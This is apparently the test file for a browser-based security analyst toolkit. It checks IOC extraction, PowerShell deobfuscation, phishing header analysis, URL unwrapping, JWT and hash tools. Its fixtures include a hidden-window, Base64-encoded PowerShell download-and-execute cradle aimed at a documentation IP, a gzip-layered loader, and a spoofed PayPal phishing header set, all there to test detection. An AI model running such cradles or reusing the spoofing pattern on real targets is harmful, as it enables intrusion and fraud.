import assert from "node:assert/strict";
import { test } from "node:test";
import { gzipSync, deflateRawSync } from "node:zlib";

import { classifyIPv4, cidrContains, formatIPv4, parseCidr } from "../assets/js/lib/ip.js";
import { defangText, extractIocs, refang } from "../assets/js/lib/ioc.js";
import { decodePowerShell } from "../assets/js/lib/powershell.js";
import { hashAll, identifyHash, md5 } from "../assets/js/lib/hash.js";
import { analyzeHeaders, orgDomain, parseHeaders } from "../assets/js/lib/email.js";
import { analyzeUrl, unwrapUrl } from "../assets/js/lib/url.js";
import { decodeJwt } from "../assets/js/lib/jwt.js";
import { formatAll, interpretTimestamp } from "../assets/js/lib/time.js";
import { runRecipe, suggest } from "../assets/js/lib/decoder.js";
import { entropyBits, generatePassword, SETS } from "../assets/js/lib/password.js";
import { ENTRIES, searchEntries } from "../assets/js/lib/winref.js";
import { TOOLS } from "../assets/js/tools.js";

const utf8 = (s) => new TextEncoder().encode(s);
const psEnc = (s) => Buffer.from(s, "utf16le").toString("base64");

// ---------- ip
test("CIDR maths", () => {
  const c = parseCidr("192.168.10.77/24");
  assert.equal(formatIPv4(c.network), "192.168.10.0");
  assert.equal(formatIPv4(c.broadcast), "192.168.10.255");
  assert.equal(c.usable, 254);
  assert.equal(formatIPv4(c.mask), "255.255.255.0");
  assert.equal(parseCidr("10.0.0.1/31").usable, 2);
  assert.equal(parseCidr("10.0.0.1/33"), null);
  assert.equal(parseCidr("10.0.0.256/8"), null);
  assert.equal(parseCidr("010.0.0.1/8"), null); // leading zeros are ambiguous (octal in some tools)
  assert.ok(cidrContains("172.16.0.0/12", "172.31.255.1"));
  assert.ok(!cidrContains("172.16.0.0/12", "172.32.0.1"));
});

test("IP classification", () => {
  assert.equal(classifyIPv4("10.1.2.3").kind, "private");
  assert.equal(classifyIPv4("8.8.8.8").kind, "public");
  assert.equal(classifyIPv4("127.0.0.1").kind, "loopback");
  assert.equal(classifyIPv4("169.254.1.1").kind, "link-local");
  assert.equal(classifyIPv4("203.0.113.9").kind, "documentation");
  assert.equal(classifyIPv4("255.255.255.255").label, "Broadcast");
  assert.equal(classifyIPv4("1.2.3"), null);
});

// ---------- ioc
test("refang handles common notations", () => {
  assert.equal(refang("hxxps[://]evil[.]com/a"), "https://evil.com/a");
  assert.equal(refang("hXXp://bad(.)org"), "http://bad.org");
  assert.equal(refang("user[at]corp[dot]com 10[.]0[.]0[.]1"), "user@corp.com 10.0.0.1");
});

test("IOC extraction", () => {
  const text = `Beacon to hxxps://evil-cdn[.]com/payload.bin?id=1). Dropped invoice.pdf and run.ps1 via System.Net.WebClient.
    C2 45.33.32.156, internal 10.0.0.5, version 1.2.3.4.5. Mail from attacker@phish.example.co.uk.
    SHA256 ${"a".repeat(64)} MD5 ${"b".repeat(32)} SHA1 ${"c".repeat(40)} CVE-2024-3400 and cve-2024-3400 again. transfer.sh too.`;
  const r = extractIocs(text);
  assert.deepEqual(r.url, ["https://evil-cdn.com/payload.bin?id=1"]);
  assert.deepEqual(r.ipv4, ["45.33.32.156", "10.0.0.5"]); // 1.2.3.4.5 is a version string
  assert.ok(r.domain.includes("evil-cdn.com"));
  assert.ok(r.domain.includes("transfer.sh"));
  assert.ok(!r.domain.some((d) => /invoice\.pdf|run\.ps1|webclient/.test(d)), r.domain.join());
  assert.deepEqual(r.email, ["attacker@phish.example.co.uk"]);
  assert.equal(r.sha256.length, 1);
  assert.equal(r.md5.length, 1);
  assert.equal(r.sha1.length, 1);
  assert.deepEqual(r.cve, ["CVE-2024-3400"]);
});

test("defangText defangs indicators only, and is idempotent", () => {
  const out = defangText("Visit https://bad.com/x. Mail a@b.org from 8.8.8.8 about report.pdf.");
  assert.equal(out, "Visit hxxps[://]bad[.]com/x. Mail a[@]b[.]org from 8[.]8[.]8[.]8 about report.pdf.");
  assert.equal(defangText(out), out);
});

// ---------- powershell
test("decodes -EncodedCommand and flags risky behaviour", async () => {
  const inner = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')";
  const r = await decodePowerShell(`powershell.exe -NoP -w hidden -enc ${psEnc(inner)}`);
  assert.equal(r.final, inner);
  assert.match(r.layers[0].label, /EncodedCommand.*UTF-16LE/);
  const msgs = r.flags.map((f) => f.message).join("|");
  assert.match(msgs, /Invoke-Expression/);
  assert.match(msgs, /Downloads/);
  assert.match(msgs, /hidden window/);
  assert.deepEqual(r.iocs.ipv4, ["198.51.100.7"]);
});

test("peels nested FromBase64String + gzip and deflate layers", async () => {
  const payload = "Write-Host 'stage two'; Invoke-WebRequest http://example.org/x";
  const gz = gzipSync(Buffer.from(payload)).toString("base64");
  const stage1 = `IEX(New-Object IO.StreamReader(New-Object IO.Compression.GzipStream((New-Object IO.MemoryStream(,[Convert]::FromBase64String('${gz}'))),[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()`;
  const r = await decodePowerShell(`powershell -e ${psEnc(stage1)}`);
  assert.equal(r.layers.length, 2);
  assert.match(r.layers[1].label, /gzip/);
  assert.equal(r.final, payload);

  const df = deflateRawSync(Buffer.from(payload)).toString("base64");
  const r2 = await decodePowerShell(`$s=New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('${df}'),[IO.Compression.CompressionMode]::Decompress)`);
  assert.equal(r2.final, payload);
});

test("plain text input is reported, not mangled", async () => {
  const r = await decodePowerShell("Get-Process | Sort CPU");
  assert.equal(r.layers.length, 1);
  assert.match(r.layers[0].label, /no Base64/);
});

// ---------- hash
test("MD5 matches known vectors", () => {
  assert.equal(md5(utf8("")), "d41d8cd98f00b204e9800998ecf8427e");
  assert.equal(md5(utf8("abc")), "900150983cd24fb0d6963f7d28e17f72");
  assert.equal(md5(utf8("The quick brown fox jumps over the lazy dog")), "9e107d9d372bb6826bd81d3542a419d6");
  assert.equal(md5(utf8("a".repeat(1000))), "cabe45dcc9ae5b66ba86600cca6b8ba8");
});

test("SHA digests and identification", async () => {
  const h = await hashAll(utf8("abc"));
  assert.equal(h["SHA-256"], "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad");
  assert.equal(h["SHA-1"], "a9993e364706816aba3e25717850c26c9cd0d89d");
  assert.equal(identifyHash(h["SHA-256"]), "SHA-256");
  assert.equal(identifyHash("xyz"), null);
});

// ---------- email
const PHISH = `Received: from mail.corp.example (mail.corp.example [10.0.0.25])
	by mx.corp.example; Mon, 3 Nov 2026 09:00:40 +0000
Received: from sender.bad-host.example (unknown [185.220.101.4])
	by mail.corp.example with ESMTP id abc; Mon, 3 Nov 2026 09:00:05 +0000
Authentication-Results: mx.corp.example; spf=fail smtp.mailfrom=bad-host.example;
 dkim=none; dmarc=fail header.from=paypal.com
From: "PayPal <service@paypal.com>" <alerts@paypa1-secure.example>
Reply-To: billing@another.example
Return-Path: <bounce@bad-host.example>
To: victim@corp.example
Subject: Your account is limited
Message-ID: <123@bad-host.example>
Date: Mon, 3 Nov 2026 09:00:00 +0000

body here: From: not-a-header`;

test("header parsing unfolds and stops at the body", () => {
  const h = parseHeaders(PHISH);
  assert.equal(h.filter((x) => x.name === "Received").length, 2);
  assert.match(h.find((x) => x.name === "Authentication-Results").value, /dmarc=fail/);
  assert.equal(h.find((x) => x.name === "From").value.includes("paypa1"), true);
  assert.ok(!h.some((x) => x.value.includes("not-a-header")));
});

test("phishing header analysis", () => {
  const r = analyzeHeaders(PHISH);
  assert.deepEqual(r.auth, { spf: "fail", dkim: "none", dmarc: "fail" });
  assert.equal(r.hops[0].ip, "185.220.101.4"); // oldest first
  assert.equal(r.origin.ip, "185.220.101.4");
  assert.equal(r.hops[1].delaySeconds, 35);
  const titles = r.findings.map((f) => f.title);
  assert.ok(titles.includes("SPF failed"));
  assert.ok(titles.includes("DMARC failed"));
  assert.ok(titles.includes("Reply-To points to a different domain"));
  assert.ok(titles.includes("Display name contains a different address"));
  assert.ok(titles.includes("From and Return-Path domains differ"));
});

test("clean headers give no strong signals", () => {
  const r = analyzeHeaders(`Authentication-Results: mx; spf=pass; dkim=pass; dmarc=pass
From: Alice <alice@corp.co.uk>
Return-Path: <alice@mail.corp.co.uk>
Message-ID: <x@corp.co.uk>`);
  assert.ok(r.findings.every((f) => ["low", "info"].includes(f.severity)), JSON.stringify(r.findings));
  assert.equal(orgDomain("mail.corp.co.uk"), "corp.co.uk");
});

// ---------- url
test("unwraps Safe Links and Proofpoint", () => {
  const target = "https://evil.example/login?a=1&b=2";
  const safelinks = `https://nam02.safelinks.protection.outlook.com/?url=${encodeURIComponent(target)}&data=05%7C01&reserved=0`;
  assert.deepEqual(unwrapUrl(safelinks), { steps: [{ via: "Microsoft Safe Links", url: target }], final: target });

  const v2 = "https://urldefense.proofpoint.com/v2/url?u=https-3A__evil.example_login-3Fa-3D1&d=DwMF&c=x";
  assert.equal(unwrapUrl(v2).final, "https://evil.example/login?a=1");

  // v3: characters Proofpoint cannot keep are "*" with the originals Base64URL-encoded after "__;"
  const v3 = "https://urldefense.com/v3/__https://evil.example/a*b?c=1__;Iw!!ACWV5N9M2RV99hQ!abc$";
  assert.equal(unwrapUrl(v3).final, "https://evil.example/a#b?c=1");

  const nested = `https://www.google.com/url?q=${encodeURIComponent(safelinks)}`;
  assert.equal(unwrapUrl(nested).steps.length, 2);
  assert.equal(unwrapUrl("https://example.com").steps.length, 0);
});

test("URL risk flags", () => {
  const r = analyzeUrl("http://paypal.com@198.51.100.4:8080/invoice.exe");
  const msgs = r.flags.map((f) => f.message).join("|");
  assert.match(msgs, /user@/);
  assert.match(msgs, /raw IP/);
  assert.match(msgs, /HTTP/);
  assert.match(msgs, /EXE/);
  assert.match(msgs, /port 8080/);
  assert.match(analyzeUrl("https://microsoft-login.xn--80ak6aa92e.com/").flags.map((f) => f.message).join(), /Punycode/);
  assert.equal(analyzeUrl("https://www.microsoft.com/en-us").flags.length, 0);
  assert.equal(analyzeUrl("not a url"), null);
  assert.equal(analyzeUrl("https://a.com/%E0%A4%A").path, "/%E0%A4%A"); // malformed escapes don't crash
});

// ---------- jwt
test("JWT decoding and warnings", () => {
  const b64u = (o) => Buffer.from(JSON.stringify(o)).toString("base64url");
  const token = `${b64u({ alg: "none", typ: "JWT" })}.${b64u({ sub: "bob", exp: 1000 })}.`;
  const r = decodeJwt(token, 2_000_000);
  assert.equal(r.payload.sub, "bob");
  const msgs = r.warnings.map((w) => w.message).join("|");
  assert.match(msgs, /unsigned/);
  assert.match(msgs, /expired/);
  assert.throws(() => decodeJwt("abc"), /three/);
  assert.throws(() => decodeJwt("a.b.c.d.e"), /JWE/);
  assert.throws(() => decodeJwt("e30.notjson.x"), /payload/);
});

// ---------- time
test("timestamp interpretation", () => {
  const fmt = (input) => Object.fromEntries(interpretTimestamp(input).map((x) => [x.format, x.date.toISOString()]));
  assert.equal(fmt("1762160400")["Unix epoch (seconds)"], "2025-11-03T09:00:00.000Z");
  assert.equal(fmt("1762160400000")["Unix epoch (milliseconds)"], "2025-11-03T09:00:00.000Z");
  assert.equal(fmt("134066340000000000")["Windows FILETIME / LDAP (100 ns since 1601)"], "2025-11-03T09:00:00.000Z");
  assert.equal(fmt("13406634000000000")["Chrome / WebKit (µs since 1601)"], "2025-11-03T09:00:00.000Z");
  assert.equal(fmt("0x01DC4CA03C096800")["Windows FILETIME (hex)"], "2025-11-03T09:00:00.000Z");
  assert.equal(fmt("2025-11-03 09:00:00Z")["Date string"], "2025-11-03T09:00:00.000Z");
  assert.deepEqual(interpretTimestamp("hello"), []);
  const all = Object.fromEntries(formatAll(new Date("2025-11-03T09:00:00Z")));
  assert.equal(all["Windows FILETIME / LDAP"], "134066340000000000");
  assert.equal(all["Unix seconds"], "1762160400");
});

// ---------- decoder
test("decoder recipes", () => {
  assert.equal(runRecipe(["base64-decode"], "aGVsbG8=").output, "hello");
  assert.equal(runRecipe(["base64-decode"], psEnc("whoami")).output, "whoami"); // UTF-16LE auto
  assert.equal(runRecipe(["hex-decode"], "68 65 6c 6c 6f").output, "hello");
  assert.equal(runRecipe(["url-decode", "base64-decode"], "aGVsbG8%3D").output, "hello");
  assert.equal(runRecipe(["html-decode"], "&lt;a&gt; &#x41;&#66;").output, "<a> AB");
  assert.equal(runRecipe(["charcode-decode"], "104,105").output, "hi");
  assert.equal(runRecipe(["remove-ps-obfuscation"], "I`E`X ('Down'+'loadString')").output, "IEX ('DownloadString')");
  const bad = runRecipe(["hex-decode", "rot13"], "zz");
  assert.equal(bad.steps.length, 1);
  assert.ok(bad.steps[0].error);
  assert.deepEqual(suggest("aGVsbG8gd29ybGQ="), ["base64-decode"]);
  assert.ok(suggest("a%20b").includes("url-decode"));
});

// ---------- password
test("password generator", () => {
  const p = generatePassword(24, { symbols: false });
  assert.equal(p.length, 24);
  assert.match(p, /[a-z]/);
  assert.match(p, /[A-Z]/);
  assert.match(p, /\d/);
  assert.doesNotMatch(p, /[!@#$%^&*]/);
  assert.doesNotMatch(generatePassword(200, { avoidAmbiguous: true }), /[Il1O0o]/);
  assert.throws(() => generatePassword(10, { lower: false, upper: false, digits: false, symbols: false }));
  assert.equal(entropyBits(20, SETS.lower.length), 94);
});

// ---------- reference data and registry
test("Windows reference search", () => {
  assert.equal(searchEntries("4625")[0].name, "Failed logon");
  assert.equal(searchEntries("0xC000006A")[0].name, "Wrong password");
  assert.ok(searchEntries("kerberoast").some((e) => e.code === "4769"));
  assert.ok(searchEntries("", "Logon type").every((e) => e.kind === "Logon type"));
  assert.ok(ENTRIES.every((e) => e.name), "every entry has a name");
});

test("tool registry is consistent", () => {
  const slugs = TOOLS.map((t) => t.slug);
  assert.equal(new Set(slugs).size, slugs.length);
  for (const t of TOOLS) {
    assert.ok(t.name && t.description && t.category, t.slug);
    assert.match(t.slug, /^[a-z0-9-]+$/);
  }
});
